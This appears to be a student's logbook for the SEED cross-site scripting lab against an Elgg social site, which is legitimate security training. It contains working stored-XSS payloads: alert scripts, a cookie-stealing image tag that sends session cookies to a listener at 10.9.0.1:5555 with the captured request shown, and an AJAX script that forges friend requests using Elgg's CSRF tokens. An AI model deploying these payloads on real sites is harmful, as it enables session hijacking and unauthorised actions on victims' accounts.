# Loogbook 7 - Cross-Site Scripting (XSS) Attack Lab

## Question 1

### Task 1 - Posting a Malicious Message to Display an Alert Window

For this task we inserted the following script:

```javascript
<script>alert('XSS');</script>
```

Into the brief description  on the profile in order to embed the script in the profile as expected for this task.
We injected the script using alice whose password is seedalice. Then switch users to see if the attack was successful and using bob we verified that the script was correctly executed since an alert window appeared with "XSS" written.

![image](assets/logbook7/task1.png)

### Task 2 - Posting a Malicious Message to Display Cookies

In this task we also need to embed a script in the user profile. However, differently from the previous one the alert will contain the session cookies of the victim.

The script used for this task is as follows:

```javascript
<script>alert(document.cookie);</script>
```

We inputted the script into the brief description section of alice's profile. Then used bob to verify the success of the attack.

![image](assets/logbook7/task2.png)

### Task 3 - Stealing Cookies from the Victim's Machine

Like in the previous task we have to embed the script in alice's profile and confirm the success of the attack using bob.
The script used for this task:

```javascript
<script>document.write('<img src=http://10.9.0.1:5555?c='+ escape(document.cookie) + '   >');</script>
```

Unlike the other task to confirm the attack's success, we needed to listen to port 5555 where we received the get request made using the script.

```bash
[11/12/25]seed@VM:~/.../Labsetup$ nc -lknv 5555
Listening on 0.0.0.0 5555
Connection received on 10.0.2.15 41678
GET /?c=Elgg%3D6bp1i4patgmuthepp8oigblh8u HTTP/1.1
Host: 10.9.0.1:5555
User-Agent: Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:83.0) Gecko/20100101 Firefox/83.0
Accept: image/webp,*/*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Connection: keep-alive
Referer: http://www.seed-server.com/profile/alice
```

![image](assets/logbook7/task3.png)

### Task 4 - Becoming the Victim's Friend

For this task, we need to construct a XSS script that automatically adds the current user as a friend of Samy.

By inspecting the HTML code of the page, we can identify the endpoint for adding a new friend by checking the `href` attribute in the "Add friend" button's `<a>` tag.

![image](assets/logbook7/task4-1.png)

To build the malicious script, we use the provided template and update the `sendurl` variable to include the correct endpoint and required tokens. This script should be placed in any input field of Samy's profile.

```javascript
<script type="text/javascript">
    window.onload = function () {
        var Ajax = null;
        var ts = "&__elgg_ts=" + elgg.security.token.__elgg_ts;
        var token = "&__elgg_token=" + elgg.security.token.__elgg_token;
        var sendurl = "http://www.seed-server.com/action/friends/add?friend=59" + ts + token + ts + token;

        Ajax = new XMLHttpRequest();
        Ajax.open("GET", sendurl, true);
        Ajax.send();
    }
</script>
```

The two variables `__elgg_token` and `__elgg_ts` are security values used by Elgg to protect actions from CSRF (Cross-Site Request Forgery). `__elgg_token` is a random token tied to the user's session, while `__elgg_ts` is a timestamp that helps the server validate the token.

The two JavaScript lines above build URL parameters that include these values: `var ts = "&__elgg_ts=" + elgg.security.token.__elgg_ts;` reads the timestamp from the page's `elgg.security.token` object and formats it as a URL parameter. `var token = "&__elgg_token=" + elgg.security.token.__elgg_token;` does the same for the CSRF token. Appending `ts` and `token` to the request mimics a legitimate request and convinces the server that the action is coming from an authenticated page visit.

Now, whenever a visitor opens Samy's profile, the script runs and silently sends the request to add Samy as friend.

![image](assets/logbook7/task4-2.png)
